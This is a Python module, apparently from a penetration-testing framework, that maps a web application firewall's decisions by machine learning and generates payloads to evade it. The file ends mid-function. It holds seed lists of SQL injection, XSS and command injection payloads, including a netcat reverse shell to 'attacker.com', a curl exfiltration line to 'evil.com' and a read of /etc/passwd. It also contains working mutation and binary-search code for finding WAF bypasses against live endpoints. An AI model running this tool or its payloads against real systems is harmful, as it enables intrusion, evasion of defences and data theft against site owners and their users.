"""
WAF Adversarial ML — Learn and exploit WAF decision boundaries via gradient probing.

Traditional WAF bypass relies on manually crafted encoding tricks and known bypasses.
This module treats WAF evasion as a machine learning problem:

1. Featurize payloads into numeric vectors (keyword counts, entropy, encoding depth, etc.)
2. Probe the WAF with thousands of payloads along feature gradients
3. Fit a logistic regression surrogate model of the WAF decision function
4. Generate payloads that sit just inside the "allowed" region near the decision boundary
5. Binary search for minimal transformations that flip a blocked payload to allowed

This is impossible for humans because:
- A human cannot probe 10,000+ payloads and mentally fit a decision boundary
- The feature space has 20+ dimensions; humans reason in 2-3
- Binary search across encoding/mutation space requires 100s of rapid iterations
- The surrogate model learns WAF-specific blind spots that no ruleset covers

Pure Python implementation — no sklearn/numpy/scipy required.

Redis keys:
  waf_ml:{run_id}:{domain}:probes    — Cached probe results (JSON list)
  waf_ml:{run_id}:{domain}:boundary  — Serialized decision boundary model

Feature flag: VEXT_WAF_ADVERSARIAL_ML_ENABLED (default false)
"""
from __future__ import annotations

import hashlib
import json
import logging
import math
import os
import random
import re
import time
import urllib.parse
from dataclasses import asdict, dataclass, field
from typing import Any, Callable, Dict, List, Optional, Set, Tuple
from urllib.parse import urlparse

logger = logging.getLogger(__name__)

WAF_ADVERSARIAL_ML_ENABLED = os.getenv(
    "VEXT_WAF_ADVERSARIAL_ML_ENABLED", "false"
).lower() in ("true", "1", "yes")

_REDIS_TTL_S = 3600  # 1 hour — probes are target-specific and ephemeral

# ---------------------------------------------------------------------------
# Feature extraction constants
# ---------------------------------------------------------------------------

SQL_KEYWORDS = [
    "SELECT", "UNION", "INSERT", "UPDATE", "DELETE", "DROP", "FROM", "WHERE",
    "AND", "OR", "ORDER", "GROUP", "BY", "HAVING", "LIMIT", "JOIN", "INTO",
    "VALUES", "SET", "CREATE", "ALTER", "TABLE", "NULL", "LIKE", "BETWEEN",
    "EXISTS", "CASE", "WHEN", "THEN", "ELSE", "END", "SLEEP", "BENCHMARK",
    "WAITFOR", "CONCAT", "CHAR", "SUBSTRING", "IF",
]

XSS_KEYWORDS = [
    "script", "onerror", "onload", "onmouseover", "onfocus", "onblur",
    "onclick", "alert", "prompt", "confirm", "eval", "javascript",
    "document", "window", "innerHTML", "outerHTML", "src", "href",
    "data:", "vbscript", "expression", "import", "svg", "img",
]

COMMAND_KEYWORDS = [
    "exec", "system", "passthru", "shell_exec", "popen", "proc_open",
    "eval", "assert", "preg_replace", "create_function", "call_user_func",
    "cmd", "powershell", "bash", "/bin/sh", "/etc/passwd", "wget", "curl",
]

SPECIAL_CHARS = set("'\"<>;|&`$(){}[]\\!@#%^*~")

# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------


@dataclass
class ProbeResult:
    """Result of a single WAF probe."""
    payload: str
    features: List[float]
    blocked: bool
    status_code: int = 0
    response_time_ms: float = 0.0
    response_snippet: str = ""
    timestamp: float = 0.0

    def __post_init__(self):
        if not self.timestamp:
            self.timestamp = time.time()


@dataclass
class DecisionBoundary:
    """Logistic regression model of WAF decision boundary."""
    weights: List[float]
    bias: float = 0.0
    accuracy: float = 0.0
    n_probes: int = 0
    feature_names: List[str] = field(default_factory=list)
    trained_at: float = 0.0

    def predict_proba(self, features: List[float]) -> float:
        """Probability of being BLOCKED (class 1)."""
        z = self.bias + sum(w * f for w, f in zip(self.weights, features))
        return _sigmoid(z)

    def predict(self, features: List[float], threshold: float = 0.5) -> bool:
        """True if payload predicted BLOCKED."""
        return self.predict_proba(features) >= threshold

    def to_dict(self) -> Dict[str, Any]:
        return asdict(self)

    @classmethod
    def from_dict(cls, d: Dict[str, Any]) -> "DecisionBoundary":
        return cls(**d)


@dataclass
class SurrogateWAF:
    """Local surrogate model for offline payload testing."""
    boundary: DecisionBoundary
    false_positive_rate: float = 0.0
    false_negative_rate: float = 0.0
    calibration_probes: int = 0

    def test_payload(self, payload: str) -> Tuple[bool, float]:
        """Test payload against surrogate. Returns (blocked, confidence)."""
        features = featurize_payload(payload)
        prob = self.boundary.predict_proba(features)
        return (prob >= 0.5, prob)

    def batch_test(self, payloads: List[str]) -> List[Tuple[str, bool, float]]:
        """Test multiple payloads. Returns (payload, blocked, confidence)."""
        results = []
        for p in payloads:
            blocked, conf = self.test_payload(p)
            results.append((p, blocked, conf))
        return results


# ---------------------------------------------------------------------------
# Pure Python math utilities
# ---------------------------------------------------------------------------

def _sigmoid(z: float) -> float:
    """Numerically stable sigmoid."""
    if z >= 0:
        return 1.0 / (1.0 + math.exp(-z))
    ez = math.exp(z)
    return ez / (1.0 + ez)


def _dot(a: List[float], b: List[float]) -> float:
    return sum(x * y for x, y in zip(a, b))


def _vec_add(a: List[float], b: List[float]) -> List[float]:
    return [x + y for x, y in zip(a, b)]


def _vec_sub(a: List[float], b: List[float]) -> List[float]:
    return [x - y for x, y in zip(a, b)]


def _vec_scale(a: List[float], s: float) -> List[float]:
    return [x * s for x in a]


def _vec_norm(a: List[float]) -> float:
    return math.sqrt(sum(x * x for x in a))


def _shannon_entropy(data: str) -> float:
    """Shannon entropy of a string in bits."""
    if not data:
        return 0.0
    freq: Dict[str, int] = {}
    for ch in data:
        freq[ch] = freq.get(ch, 0) + 1
    n = len(data)
    return -sum((c / n) * math.log2(c / n) for c in freq.values() if c > 0)


# ---------------------------------------------------------------------------
# Feature extraction
# ---------------------------------------------------------------------------

FEATURE_NAMES = [
    # SQL keyword counts (38 features)
    *[f"sql_{kw.lower()}" for kw in SQL_KEYWORDS],
    # XSS keyword counts (24 features)
    *[f"xss_{kw.lower()}" for kw in XSS_KEYWORDS],
    # Command injection keyword counts (16 features)
    *[f"cmd_{kw.lower()}" for kw in COMMAND_KEYWORDS],
    # Structural features (12 features)
    "length",
    "entropy",
    "special_char_ratio",
    "url_encoding_ratio",
    "double_encoding_ratio",
    "unicode_escape_ratio",
    "html_entity_ratio",
    "comment_count",
    "nested_encoding_depth",
    "max_keyword_density",
    "uppercase_ratio",
    "digit_ratio",
]

NUM_FEATURES = len(FEATURE_NAMES)


def featurize_payload(payload: str) -> List[float]:
    """Extract feature vector from a payload string.

    Returns a list of floats with NUM_FEATURES dimensions. Each feature is
    normalized to roughly [0, 1] range for logistic regression stability.

    Features:
    - Keyword counts (SQL, XSS, command injection) — normalized by payload length
    - Shannon entropy — normalized to [0, 1] via /8.0
    - Special character ratio
    - URL encoding ratio (% sequences)
    - Double-encoding ratio (%25 sequences)
    - Unicode escape ratio
    - HTML entity ratio (& sequences)
    - Comment count (/**/, --, #, //)
    - Nested encoding depth estimate
    - Max keyword density in any 50-char window
    - Uppercase ratio
    - Digit ratio
    """
    features: List[float] = []
    payload_upper = payload.upper()
    payload_lower = payload.lower()
    n = max(len(payload), 1)

    # -- SQL keyword counts (normalized) --
    for kw in SQL_KEYWORDS:
        count = payload_upper.count(kw)
        features.append(min(count / max(n / 10, 1), 1.0))

    # -- XSS keyword counts (normalized) --
    for kw in XSS_KEYWORDS:
        count = payload_lower.count(kw.lower())
        features.append(min(count / max(n / 10, 1), 1.0))

    # -- Command injection keyword counts (normalized) --
    for kw in COMMAND_KEYWORDS:
        count = payload_lower.count(kw.lower())
        features.append(min(count / max(n / 10, 1), 1.0))

    # -- Structural features --

    # Length (log-normalized)
    features.append(min(math.log1p(n) / 10.0, 1.0))

    # Shannon entropy (normalized by theoretical max ~8 bits)
    features.append(_shannon_entropy(payload) / 8.0)

    # Special character ratio
    special_count = sum(1 for c in payload if c in SPECIAL_CHARS)
    features.append(special_count / n)

    # URL encoding ratio (% followed by hex)
    url_encoded = len(re.findall(r"%[0-9a-fA-F]{2}", payload))
    features.append(min(url_encoded * 3 / n, 1.0))

    # Double encoding ratio (%25xx patterns)
    double_encoded = len(re.findall(r"%25[0-9a-fA-F]{2}", payload))
    features.append(min(double_encoded * 5 / n, 1.0))

    # Unicode escape ratio (\uXXXX or %uXXXX)
    unicode_escapes = len(re.findall(r"(?:%u|\\u)[0-9a-fA-F]{4}", payload))
    features.append(min(unicode_escapes * 6 / n, 1.0))

    # HTML entity ratio (&xxx; patterns)
    html_entities = len(re.findall(r"&(?:#x?)?[0-9a-zA-Z]+;", payload))
    features.append(min(html_entities * 5 / n, 1.0))

    # Comment count
    comments = (
        payload.count("/*") + payload.count("*/")
        + payload.count("--") + payload.count("//")
        + payload.count("#")
    )
    features.append(min(comments / 10.0, 1.0))

    # Nested encoding depth estimate
    depth = _estimate_encoding_depth(payload)
    features.append(min(depth / 5.0, 1.0))

    # Max keyword density in any 50-char window
    features.append(_max_keyword_density(payload, window=50))

    # Uppercase ratio
    upper_count = sum(1 for c in payload if c.isupper())
    features.append(upper_count / n)

    # Digit ratio
    digit_count = sum(1 for c in payload if c.isdigit())
    features.append(digit_count / n)

    return features


def _estimate_encoding_depth(payload: str) -> int:
    """Estimate how many layers of encoding are applied."""
    depth = 0
    current = payload
    for _ in range(10):  # max 10 decode rounds
        decoded = urllib.parse.unquote(current)
        if decoded == current:
            break
        current = decoded
        depth += 1
    return depth


def _max_keyword_density(payload: str, window: int = 50) -> float:
    """Max fraction of a sliding window occupied by SQL/XSS keywords."""
    if len(payload) <= window:
        return _keyword_density_in(payload)
    max_density = 0.0
    for i in range(0, len(payload) - window + 1, 5):  # step 5 for speed
        chunk = payload[i:i + window]
        d = _keyword_density_in(chunk)
        if d > max_density:
            max_density = d
    return max_density


def _keyword_density_in(text: str) -> float:
    """Fraction of text occupied by known keywords."""
    text_upper = text.upper()
    total_chars = 0
    for kw in SQL_KEYWORDS + [k.upper() for k in XSS_KEYWORDS]:
        idx = 0
        while True:
            pos = text_upper.find(kw, idx)
            if pos == -1:
                break
            total_chars += len(kw)
            idx = pos + len(kw)
    return min(total_chars / max(len(text), 1), 1.0)


# ---------------------------------------------------------------------------
# Logistic regression (pure Python, SGD with momentum)
# ---------------------------------------------------------------------------

def _logistic_regression_fit(
    X: List[List[float]],
    y: List[int],
    lr: float = 0.1,
    epochs: int = 200,
    l2_lambda: float = 0.01,
    momentum: float = 0.9,
) -> Tuple[List[float], float]:
    """Fit logistic regression via mini-batch SGD with momentum.

    Args:
        X: Feature matrix (list of feature vectors)
        y: Labels (0 = allowed, 1 = blocked)
        lr: Learning rate
        epochs: Training epochs
        l2_lambda: L2 regularization strength
        momentum: SGD momentum factor

    Returns:
        (weights, bias) tuple
    """
    if not X:
        return [0.0] * NUM_FEATURES, 0.0

    n_features = len(X[0])
    n_samples = len(X)
    weights = [0.0] * n_features
    bias = 0.0

    # Momentum accumulators
    v_w = [0.0] * n_features
    v_b = 0.0

    for epoch in range(epochs):
        # Shuffle indices
        indices = list(range(n_samples))
        random.shuffle(indices)

        # Mini-batch gradient descent (batch size 32)
        batch_size = min(32, n_samples)
        for batch_start in range(0, n_samples, batch_size):
            batch_end = min(batch_start + batch_size, n_samples)
            batch_indices = indices[batch_start:batch_end]
            bs = len(batch_indices)

            grad_w = [0.0] * n_features
            grad_b = 0.0

            for i in batch_indices:
                z = bias + _dot(weights, X[i])
                pred = _sigmoid(z)
                error = pred - y[i]

                for j in range(n_features):
                    grad_w[j] += error * X[i][j] / bs
                grad_b += error / bs

            # L2 regularization
            for j in range(n_features):
                grad_w[j] += l2_lambda * weights[j]

            # Momentum update
            for j in range(n_features):
                v_w[j] = momentum * v_w[j] - lr * grad_w[j]
                weights[j] += v_w[j]
            v_b = momentum * v_b - lr * grad_b
            bias += v_b

    return weights, bias


def _logistic_regression_accuracy(
    X: List[List[float]], y: List[int], weights: List[float], bias: float
) -> float:
    """Compute classification accuracy."""
    if not X:
        return 0.0
    correct = 0
    for features, label in zip(X, y):
        pred = 1 if _sigmoid(bias + _dot(weights, features)) >= 0.5 else 0
        if pred == label:
            correct += 1
    return correct / len(X)


# ---------------------------------------------------------------------------
# Payload generation and mutation
# ---------------------------------------------------------------------------

# Base payloads by vuln type (seeds for probing)
_SEED_PAYLOADS: Dict[str, List[str]] = {
    "sqli": [
        "' OR 1=1--",
        "' UNION SELECT NULL--",
        "1' AND SLEEP(5)--",
        "' OR ''='",
        "admin'--",
        "1; DROP TABLE users--",
        "' UNION SELECT username,password FROM users--",
        "1' ORDER BY 10--",
        "-1' UNION SELECT 1,2,3--",
        "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
        "' OR 1=1 LIMIT 1--",
        "1' AND (SELECT COUNT(*) FROM users)>0--",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "\"><script>alert(1)</script>",
        "'-alert(1)-'",
        "<img src=x onerror=prompt(1)>",
        "<iframe src=javascript:alert(1)>",
        "{{constructor.constructor('return this')().alert(1)}}",
        "${alert(1)}",
        "<math><mtext><table><mglyph><svg><mtext><style><img src onerror=alert(1)>",
    ],
    "cmdi": [
        "; ls -la",
        "| cat /etc/passwd",
        "`whoami`",
        "$(id)",
        "; ping -c 1 127.0.0.1",
        "| nc -e /bin/sh attacker.com 4444",
        "&& curl http://evil.com/?x=$(whoami)",
        "'; exec('id');",
        "%0aid",
        "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
    ],
}

# Mutation operators for generating probe variants
_MUTATIONS: List[Callable[[str], str]] = []


def _register_mutation(fn: Callable[[str], str]) -> Callable[[str], str]:
    _MUTATIONS.append(fn)
    return fn


@_register_mutation
def _mut_url_encode(payload: str) -> str:
    """Single-layer URL encoding of special characters."""
    return urllib.parse.quote(payload, safe="")


@_register_mutation
def _mut_double_url_encode(payload: str) -> str:
    """Double URL encoding."""
    return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")


@_register_mutation
def _mut_case_swap(payload: str) -> str:
    """Random case swapping."""
    return "".join(
        c.upper() if random.random() > 0.5 else c.lower()
        for c in payload
    )


@_register_mutation
def _mut_comment_inject(payload: str) -> str:
    """Inject SQL comments between keywords."""
    return re.sub(r"(?<=\w)\s+(?=\w)", "/**/", payload)


@_register_mutation
def _mut_null_byte(payload: str) -> str:
    """Insert null bytes."""
    mid = len(payload) // 2
    return payload[:mid] + "%00" + payload[mid:]


@_register_mutation
def _mut_tab_newline(payload: str) -> str:
    """Replace spaces with tabs/newlines."""
    replacements = ["%09", "%0a", "%0d"]
    return re.sub(r"\s+", lambda _: random.choice(replacements), payload)


@_register_mutation
def _mut_html_entities(payload: str) -> str:
    """Convert characters to HTML entities."""
    entity_map = {
        "<": "&lt;", ">": "&gt;", "'": "&#39;", '"': "&quot;",
        "&": "&amp;", "/": "&#47;", "=": "&#61;",
    }
    return "".join(entity_map.get(c, c) for c in payload)


@_register_mutation
def _mut_unicode_escape(payload: str) -> str:
    """Convert to unicode escapes."""
    result = []
    for c in payload:
        if ord(c) < 128 and random.random() > 0.5:
            result.append(f"%u{ord(c):04x}")
        else:
            result.append(c)
    return "".join(result)


@_register_mutation
def _mut_concat_break(payload: str) -> str:
    """Break keywords using string concatenation (SQL-specific)."""
    for kw in ["SELECT", "UNION", "INSERT", "DELETE", "UPDATE"]:
        if kw in payload.upper():
            pattern = re.compile(re.escape(kw), re.IGNORECASE)
            match = pattern.search(payload)
            if match:
                word = match.group()
                mid = len(word) // 2
                replacement = f"CONCAT('{word[:mid]}','{word[mid:]}')"
                payload = payload[:match.start()] + replacement + payload[match.end():]
                break
    return payload


@_register_mutation
def _mut_hex_encode(payload: str) -> str:
    """Hex-encode a portion of the payload."""
    result = []
    for c in payload:
        if c.isalpha() and random.random() > 0.6:
            result.append(f"\\x{ord(c):02x}")
        else:
            result.append(c)
    return "".join(result)


@_register_mutation
def _mut_base64_wrapper(payload: str) -> str:
    """Wrap in base64 eval pattern (for XSS)."""
    import base64
    encoded = base64.b64encode(payload.encode()).decode()
    return f"eval(atob('{encoded}'))"


@_register_mutation
def _mut_whitespace_pad(payload: str) -> str:
    """Add variable-width whitespace padding."""
    pad_chars = [" ", "\t", "\n", "\r", "\f", "\v"]
    result = []
    for c in payload:
        result.append(c)
        if random.random() > 0.7:
            result.append(random.choice(pad_chars))
    return "".join(result)


def _apply_random_mutations(payload: str, n_mutations: int = 1) -> str:
    """Apply 1-N random mutations to a payload."""
    n = min(n_mutations, len(_MUTATIONS))
    chosen = random.sample(_MUTATIONS, k=n)
    result = payload
    for mut in chosen:
        try:
            result = mut(result)
        except Exception:
            pass
    return result


def _generate_gradient_payloads(
    seed_payloads: List[str],
    boundary: Optional[DecisionBoundary],
    n_payloads: int,
) -> List[str]:
    """Generate payloads that explore the feature gradient of the decision boundary.

    If no boundary is fitted yet, generates random mutations of seeds.
    If boundary is available, biases mutations toward the decision surface.
    """
    payloads: List[str] = []

    if not boundary:
        # Random mutation exploration
        for _ in range(n_payloads):
            seed = random.choice(seed_payloads)
            n_mut = random.randint(1, 3)
            payloads.append(_apply_random_mutations(seed, n_mut))
        return payloads

    # Feature-gradient-guided generation
    # Find which features have highest absolute weight (most discriminative)
    weight_abs = [(abs(w), i) for i, w in enumerate(boundary.weights)]
    weight_abs.sort(reverse=True)
    top_features = [idx for _, idx in weight_abs[:10]]

    for _ in range(n_payloads):
        seed = random.choice(seed_payloads)
        features = featurize_payload(seed)
        prob = boundary.predict_proba(features)

        if prob >= 0.5:
            # Currently blocked — apply mutations that decrease discriminative features
            # More mutations to push harder into allowed space
            n_mut = random.randint(2, 4)
        else:
            # Currently allowed — mild mutations to stay near boundary
            n_mut = random.randint(1, 2)

        mutated = _apply_random_mutations(seed, n_mut)
        payloads.append(mutated)

    return payloads


# ---------------------------------------------------------------------------
# WAFBoundaryMapper — the main class
# ---------------------------------------------------------------------------

class WAFBoundaryMapper:
    """Map WAF decision boundaries via adversarial ML probing.

    Treats a WAF as a black-box classifier and reverse-engineers its decision
    function by probing with feature-gradient-guided payloads, fitting a
    logistic regression surrogate, then generating payloads near the boundary.

    Workflow:
    1. featurize_payload(payload) → feature vector
    2. probe_decision_boundary(endpoint, vuln_type) → fit boundary model
    3. generate_boundary_payloads(boundary) → payloads near decision surface
    4. binary_search_bypass(endpoint, payload) → find minimal evasion
    5. train_surrogate_waf(probes) → local WAF model for offline testing

    All probing is done via the provided HTTP client (respects scope).
    """

    def __init__(
        self,
        run_id: str,
        agent_id: str = "",
        redis_client: Any = None,
        http_client: Any = None,
        scope_domains: Optional[List[str]] = None,
        max_rps: float = 10.0,
    ):
        self._run_id = run_id
        self._agent_id = agent_id
        self._redis = redis_client
        self._http = http_client  # httpx.AsyncClient or similar
        self._scope_domains = scope_domains or []
        self._max_rps = max_rps  # max probes per second
        self._min_interval = 1.0 / max_rps if max_rps > 0 else 0.1

        # Cached probe results per domain
        self._probes: Dict[str, List[ProbeResult]] = {}
        # Fitted boundaries per domain
        self._boundaries: Dict[str, DecisionBoundary] = {}
        # Surrogate WAFs per domain
        self._surrogates: Dict[str, SurrogateWAF] = {}

        # Stats
        self._total_probes_sent = 0
        self._total_bypasses_found = 0

    # ── Public API ──────────────────────────────────────────────────────

    async def probe_decision_boundary(
        self,
        endpoint: str,
        vuln_type: str = "sqli",
        n_probes: int = 10000,
        param_name: str = "q",
    ) -> DecisionBoundary:
        """Probe a WAF endpoint to map its decision boundary.

        Sends n_probes payloads, labels each as blocked/allowed based on
        HTTP response, then fits a logistic regression decision boundary.

        Args:
            endpoint: Target URL to probe (GET param or POST body)
            vuln_type: Type of payload to generate (sqli, xss, cmdi)
            n_probes: Number of probes to send
            param_name: Parameter name to inject into

        Returns:
            DecisionBoundary model of the WAF
        """
        domain = urlparse(endpoint).hostname or ""
        if not self._is_in_scope(domain):
            logger.warning("WAFBoundaryMapper: %s not in scope, skipping", domain)
            return DecisionBoundary(
                weights=[0.0] * NUM_FEATURES, feature_names=FEATURE_NAMES
            )

        logger.info(
            "[WAFBoundaryMapper] Probing %s (type=%s, n=%d) on param '%s'",
            endpoint, vuln_type, n_probes, param_name,
        )

        seeds = _SEED_PAYLOADS.get(vuln_type, _SEED_PAYLOADS["sqli"])
        probes: List[ProbeResult] = []
        boundary: Optional[DecisionBoundary] = None

        # Adaptive probing: probe in batches, fit incrementally
        batch_size = min(500, n_probes)
        batches_sent = 0

        for batch_start in range(0, n_probes, batch_size):
            batch_end = min(batch_start + batch_size, n_probes)
            batch_n = batch_end - batch_start

            # Generate payloads — use gradient-guided once we have a boundary
            payloads = _generate_gradient_payloads(seeds, boundary, batch_n)

            # Send probes (rate-limited)
            for payload in payloads:
                probe = await self._send_probe(endpoint, payload, param_name)
                if probe:
                    probes.append(probe)
                    self._total_probes_sent += 1

            batches_sent += 1

            # Fit boundary every 2 batches for efficiency
            if batches_sent % 2 == 0 and len(probes) >= 50:
                boundary = self._fit_boundary(probes)
                logger.info(
                    "[WAFBoundaryMapper] Interim fit: accuracy=%.3f n=%d (batch %d)",
                    boundary.accuracy, len(probes), batches_sent,
                )

                # Early stop if accuracy is very high (boundary is well-mapped)
                if boundary.accuracy >= 0.98 and len(probes) >= 500:
                    logger.info(
                        "[WAFBoundaryMapper] Early stopping — boundary accuracy %.3f",
                        boundary.accuracy,
                    )
                    break

        # Final fit
        boundary = self._fit_boundary(probes)

        # Cache
        self._probes[domain] = probes
        self._boundaries[domain] = boundary
        self._cache_to_redis(domain, probes, boundary)

        logger.info(
            "[WAFBoundaryMapper] Boundary mapped for %s: accuracy=%.3f "
            "weights_nonzero=%d probes=%d (blocked=%d allowed=%d)",
            domain,
            boundary.accuracy,
            sum(1 for w in boundary.weights if abs(w) > 0.01),
            len(probes),
            sum(1 for p in probes if p.blocked),
            sum(1 for p in probes if not p.blocked),
        )

        return boundary

    def generate_boundary_payloads(
        self,
        boundary: DecisionBoundary,
        n_payloads: int = 100,
        vuln_type: str = "sqli",
        margin: float = 0.1,
    ) -> List[str]:
        """Generate payloads near the decision boundary's "allowed" side.

        Strategy:
        1. Start from blocked seed payloads
        2. Apply mutations that reduce the highest-weight features
        3. Keep only payloads that the boundary predicts as allowed
           with confidence in [0.3, 0.5) — near the boundary but on
           the safe side

        Args:
            boundary: Fitted decision boundary
            n_payloads: Number of bypass candidates to generate
            vuln_type: Vulnerability type for seed selection
            margin: Distance from boundary to target (0.0 = exactly on boundary)

        Returns:
            List of payload strings predicted to bypass the WAF
        """
        seeds = _SEED_PAYLOADS.get(vuln_type, _SEED_PAYLOADS["sqli"])
        candidates: List[Tuple[str, float]] = []  # (payload, distance_from_boundary)

        # Identify which mutations reduce "blocked" probability
        # by testing each mutation on seeds and tracking gradient
        effective_mutations: List[Callable[[str], str]] = []
        for mut in _MUTATIONS:
            delta_sum = 0.0
            for seed in seeds[:3]:
                orig_prob = boundary.predict_proba(featurize_payload(seed))
                try:
                    mutated_prob = boundary.predict_proba(featurize_payload(mut(seed)))
                    delta_sum += (orig_prob - mutated_prob)  # positive = good (reduces blocked prob)
                except Exception:
                    pass
            if delta_sum > 0:
                effective_mutations.append(mut)

        if not effective_mutations:
            effective_mutations = list(_MUTATIONS)

        # Generate candidates
        target_low = 0.5 - margin - 0.2  # e.g., 0.2
        target_high = 0.5 - margin       # e.g., 0.4

        attempts = 0
        max_attempts = n_payloads * 50  # generous budget

        while len(candidates) < n_payloads and attempts < max_attempts:
            attempts += 1
            seed = random.choice(seeds)

            # Apply 1-4 effective mutations
            n_mut = random.randint(1, 4)
            chosen = random.choices(effective_mutations, k=n_mut)
            mutated = seed
            for mut in chosen:
                try:
                    mutated = mut(mutated)
                except Exception:
                    pass

            features = featurize_payload(mutated)
            prob = boundary.predict_proba(features)

            # Accept if near boundary on the allowed side
            if target_low <= prob <= target_high:
                distance = abs(prob - 0.5)
                candidates.append((mutated, distance))
            # Also accept if clearly allowed but semantically interesting
            elif prob < target_low and _has_exploit_semantics(mutated, vuln_type):
                candidates.append((mutated, abs(prob - 0.5)))

        # Sort by proximity to boundary (closest first = most likely to bypass)
        candidates.sort(key=lambda x: x[1])
        result = [c[0] for c in candidates[:n_payloads]]

        logger.info(
            "[WAFBoundaryMapper] Generated %d boundary payloads "
            "(from %d attempts, %d effective mutations)",
            len(result), attempts, len(effective_mutations),
        )

        return result

    async def binary_search_bypass(
        self,
        endpoint: str,
        base_payload: str,
        param_name: str = "q",
        max_iterations: int = 100,
    ) -> Optional[str]:
        """Binary search for minimal transformation that bypasses the WAF.

        Takes a known-blocked payload and applies incremental mutations,
        binary searching for the minimum transformation needed to cross
        from blocked to allowed.

        Strategy:
        1. Start with full mutation stack (heavily encoded)
        2. Binary search: remove half the mutations
        3. If still allowed → remove more (find minimum)
        4. If blocked → add back some (crossed back over boundary)
        5. Return the minimally-mutated version that passes

        Args:
            endpoint: Target URL
            base_payload: Known-blocked payload
            param_name: Injection parameter
            max_iterations: Max binary search iterations

        Returns:
            Bypass payload or None if no bypass found
        """
        domain = urlparse(endpoint).hostname or ""
        if not self._is_in_scope(domain):
            return None

        logger.info(
            "[WAFBoundaryMapper] Binary search bypass for: %.60s...",
            base_payload,
        )

        # First, verify base is actually blocked
        base_probe = await self._send_probe(endpoint, base_payload, param_name)
        if base_probe and not base_probe.blocked:
            logger.info("[WAFBoundaryMapper] Base payload already allowed!")
            return base_payload

        # Build a mutation chain ordered by "invasiveness" (least to most)
        ordered_mutations = [
            _mut_case_swap,
            _mut_whitespace_pad,
            _mut_tab_newline,
            _mut_comment_inject,
            _mut_null_byte,
            _mut_url_encode,
            _mut_html_entities,
            _mut_hex_encode,
            _mut_unicode_escape,
            _mut_concat_break,
            _mut_double_url_encode,
            _mut_base64_wrapper,
        ]

        # Phase 1: Find ANY mutation combination that bypasses
        working_bypass: Optional[str] = None
        working_mutations: List[int] = []

        # Try cumulative mutations until we find a bypass
        current = base_payload
        applied: List[int] = []
        for i, mut in enumerate(ordered_mutations):
            try:
                current = mut(current)
                applied.append(i)
            except Exception:
                continue

            probe = await self._send_probe(endpoint, current, param_name)
            if probe and not probe.blocked:
                working_bypass = current
                working_mutations = list(applied)
                logger.info(
                    "[WAFBoundaryMapper] Bypass found after %d mutations",
                    len(applied),
                )
                break

        if not working_bypass:
            logger.info("[WAFBoundaryMapper] No bypass found with %d mutations", len(ordered_mutations))
            return None

        # Phase 2: Binary search to minimize — remove mutations and test
        # Start with all working mutations, try to remove each one
        minimal_mutations = list(working_mutations)

        for iteration in range(min(max_iterations, len(working_mutations))):
            if len(minimal_mutations) <= 1:
                break

            # Try removing each mutation
            best_removal: Optional[int] = None
            for remove_idx in range(len(minimal_mutations)):
                candidate_muts = minimal_mutations[:remove_idx] + minimal_mutations[remove_idx + 1:]

                # Reconstruct payload with this mutation subset
                candidate = base_payload
                for mut_idx in candidate_muts:
                    try:
                        candidate = ordered_mutations[mut_idx](candidate)
                    except Exception:
                        pass

                probe = await self._send_probe(endpoint, candidate, param_name)
                if probe and not probe.blocked:
                    best_removal = remove_idx
                    working_bypass = candidate
                    break

            if best_removal is not None:
                minimal_mutations.pop(best_removal)
            else:
                # No single mutation can be removed — we're at minimum
                break

        self._total_bypasses_found += 1
        logger.info(
            "[WAFBoundaryMapper] Minimal bypass found: %d mutations "
            "(down from %d). Payload length: %d",
            len(minimal_mutations), len(working_mutations), len(working_bypass),
        )

        return working_bypass

    def train_surrogate_waf(
        self,
        probes: List[ProbeResult],
        calibration_split: float = 0.2,
    ) -> SurrogateWAF:
        """Train a local surrogate model of the WAF for offline testing.

        Fits logistic regression on collected probes, then evaluates on
        a held-out calibration set to estimate false positive/negative rates.

        Args:
            probes: Collected probe results
            calibration_split: Fraction of probes for calibration

        Returns:
            SurrogateWAF that can test payloads offline
        """
        if not probes:
            boundary = DecisionBoundary(
                weights=[0.0] * NUM_FEATURES,
                feature_names=FEATURE_NAMES,
            )
            return SurrogateWAF(boundary=boundary)

        # Shuffle and split
        shuffled = list(probes)
        random.shuffle(shuffled)
        split_idx = max(1, int(len(shuffled) * (1.0 - calibration_split)))
        train_probes = shuffled[:split_idx]
        cal_probes = shuffled[split_idx:]

        # Fit on training set
        boundary = self._fit_boundary(train_probes)

        # Calibrate on held-out set
        fp = 0  # false positive: allowed but predicted blocked
        fn = 0  # false negative: blocked but predicted allowed
        for probe in cal_probes:
            pred = boundary.predict(probe.features)
            if pred and not probe.blocked:
                fp += 1
            elif not pred and probe.blocked:
                fn += 1

        n_cal = max(len(cal_probes), 1)
        surrogate = SurrogateWAF(
            boundary=boundary,
            false_positive_rate=fp / n_cal,
            false_negative_rate=fn / n_cal,
            calibration_probes=len(cal_probes),
        )

        logger.info(
            "[WAFBoundaryMapper] Surrogate WAF trained: accuracy=%.3f "
            "FPR=%.3f FNR=%.3f (cal_n=%d)",
            boundary.accuracy,
            surrogate.false_positive_rate,
            surrogate.false_negative_rate,
            len(cal_probes),
        )

        return surrogate

    def get_feature_importance(
        self,
        domain: str,
    ) -> List[Tuple[str, float]]:
        """Get ranked feature importance for a domain's boundary.

        Returns list of (feature_name, weight) sorted by absolute weight.
        Useful for understanding what the WAF keys on.
        """
        boundary = self._boundaries.get(domain)
        if not boundary:
            return []

        importance = [
            (name, weight)
            for name, weight in zip(FEATURE_NAMES, boundary.weights)
        ]
        importance.sort(key=lambda x: abs(x[1]), reverse=True)
        return importance

    def get_stats(self) -> Dict[str, Any]:
        """Return probing statistics."""
        return {
            "total_probes_sent": self._total_probes_sent,
            "total_bypasses_found": self._total_bypasses_found,
            "domains_mapped": list(self._boundaries.keys()),
            "boundaries": {
                domain: {
                    "accuracy": b.accuracy,
                    "n_probes": b.n_probes,
                    "trained_at": b.trained_at,
                }
                for domain, b in self._boundaries.items()
            },
        }

    # ── Internal methods ────────────────────────────────────────────────

    def _fit_boundary(self, probes: List[ProbeResult]) -> DecisionBoundary:
        """Fit logistic regression on probe results."""
        X = [p.features for p in probes]
        y = [1 if p.blocked else 0 for p in probes]

        weights, bias = _logistic_regression_fit(X, y)
